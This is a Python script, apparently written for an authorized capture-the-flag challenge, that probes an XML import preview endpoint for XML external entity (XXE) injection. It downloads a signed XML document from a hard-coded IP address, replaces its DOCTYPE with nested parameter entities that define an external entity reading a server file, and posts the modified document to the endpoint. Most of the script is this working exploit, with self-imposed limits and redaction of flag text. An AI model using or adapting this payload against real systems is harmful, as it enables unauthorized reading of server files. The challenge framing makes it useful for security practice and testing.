#!/usr/bin/env python3
"""ALT-006 — bounded diagnostic for nested internal-subset parameter entities.

Use ONLY against organizer-authorized Meridian challenge.
Windows: py meridian_alt06_pe_version_probe.py
Offline: py meridian_alt06_pe_version_probe.py --offline original.xml
Exactly one GET of the published signed XML, at most one POST to preview.
The only file entity points to already disclosed /app/requirements.txt.
No reconcile, commit, receipt, app.py, passwords, environment or flag reads.
A summary ZIP is written locally; do not upload ZIP to public GitHub.
"""
import argparse
import datetime as dt
import hashlib
import json
from pathlib import Path
import re
import sys
import time
import urllib.error
import urllib.request
import zipfile

ROOT='http://89.108.127.99:8097'
DOC='/api/documents/CLR-2610-071.xml'
PREVIEW='/api/imports/preview'
DOCTYPE=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
NARRATIVE=b'<m:Narrative>&footer;</m:Narrative>'

# Nested parameter entities known to be refused by local libxml2 2.14.6.
INJECTED=b'''<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd" [
<!ENTITY % a '
<!ENTITY &#x25; file SYSTEM "file:///app/requirements.txt">
<!ENTITY &#x25; b "<!ENTITY altProbe &#x27;&#x25;file;&#x27;>">
'>
%a;
%b;
]>'''

def build(xml):
    if len(xml)>150000 or xml.count(DOCTYPE)!=1 or xml.count(NARRATIVE)!=1:
        raise ValueError('Unexpected public document structure')
    if xml.count(b'<ds:SignatureValue>')!=1:
        raise ValueError('Missing signed document')
    return xml.replace(DOCTYPE,INJECTED,1).replace(
        NARRATIVE,b'<m:Narrative>&altProbe;</m:Narrative>',1)

def request(url,body=None):
    req=urllib.request.Request(url,method='POST' if body is not None else 'GET',
      data=body,headers={'User-Agent':'Meridian-CTF-ALT06/1.0',
      'Accept':'application/json,application/xml',
      **({'Content-Type':'application/xml'} if body is not None else {})})
    opener=urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req,timeout=12) as res:
            return res.status,res.read(150001)
    except urllib.error.HTTPError as ex:
        return ex.code,ex.read(150001)

def sanitized(raw):
    try: obj=json.loads(raw)
    except ValueError:return {'response_json':False,'body_size':len(raw)}
    if not isinstance(obj,dict):return {'response_json':True,'object_type':type(obj).__name__}
    text=str(obj.get('narrative',''))
    detail=str(obj.get('detail',''))[:180]
    # Remove any unexpected flag/token-looking text, even though no secret file is requested.
    detail=re.sub(r'CTF365\{[^}]*\}','[redacted]',detail)
    return {'response_json':True,'ok':obj.get('ok'),
            'error':str(obj.get('error',''))[:90],
            'detail':detail,
            'known_requirements_reflected':all(x in text for x in ('flask','gunicorn','lxml')),
            'narrative_length':len(text),
            'narrative_sha256':hashlib.sha256(text.encode()).hexdigest()}

def main():
    p=argparse.ArgumentParser(description=__doc__)
    p.add_argument('--offline',type=Path)
    p.add_argument('--output',type=Path,default=Path('meridian_alt06_dump.zip'))
    a=p.parse_args()
    if a.offline:
        payload=build(a.offline.read_bytes())
        print('OFFLINE payload constructed:',len(payload),'bytes')
        try:
            from lxml import etree
            parser=etree.XMLParser(load_dtd=True,resolve_entities=True,no_network=True)
            try:
                etree.fromstring(payload,parser)
                print('lxml: accepted')
            except etree.XMLSyntaxError as exc:
                print('lxml:',str(exc)[:160])
            print('Versions:',etree.LXML_VERSION,etree.LIBXML_VERSION)
        except ImportError:
            print('lxml not present (optional)')
        return 0
    rows=[]
    try:
        code,source=request(ROOT+DOC)
        rows.append({'method':'GET','path':DOC,'status':code,'bytes':len(source),
                     'sha256':hashlib.sha256(source).hexdigest()})
        print('GET source:',code)
        if code==200 and len(source)<=150000:
            payload=build(source)
            time.sleep(2.5)
            code,raw=request(ROOT+PREVIEW,payload)
            rows.append({'method':'POST','path':PREVIEW,'status':code,'summary':sanitized(raw)})
            print('POST preview:',code,rows[-1]['summary'])
        else:
            print('No POST; source not retrieved')
    except (OSError,ValueError) as err:
        rows.append({'error_type':type(err).__name__})
        print('Transport or structure error:',type(err).__name__)
    finally:
        report={'experiment':'E-ALT-006',
          'timestamp_utc':dt.datetime.now(dt.timezone.utc).isoformat(),
          'method':'GET public XML, optional one POST preview',
          'max_requests':2,'results':rows,'status':'PENDING_REMOTE_EVIDENCE',
          'flag_found':False}
        with zipfile.ZipFile(a.output,'w',zipfile.ZIP_DEFLATED) as z:
            z.writestr('summary.json',json.dumps(report,indent=2,ensure_ascii=False))
        print('Private report:',a.output)
    return 0

if __name__=='__main__':
    sys.exit(main())
